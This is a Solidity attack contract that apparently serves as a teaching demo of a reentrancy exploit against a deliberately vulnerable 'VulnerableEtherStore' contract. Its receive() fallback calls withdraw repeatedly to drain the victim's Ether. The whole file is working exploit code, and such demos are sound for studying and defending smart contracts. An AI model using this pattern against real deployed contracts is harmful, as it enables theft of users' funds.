import "./VulnerableEtherStore.sol";



contract Attacker {

    VulnerableEtherStore public victim;



    constructor(address victimAddress) {

        victim = VulnerableEtherStore(victimAddress);

    }



    // This function is called automatically when the contract receives Ether

    receive() external payable {

        // If the victim still has enough Ether, call withdraw again!

        if (address(victim).balance >= 1 ether) {

            victim.withdraw();

        }

    }



    function initiateAttack() external payable {

        // Step 1: Deposit some Ether into the victim contract

        victim.deposit{value: msg.value}();

        // Step 2: Trigger the first withdrawal

        victim.withdraw();

    }

}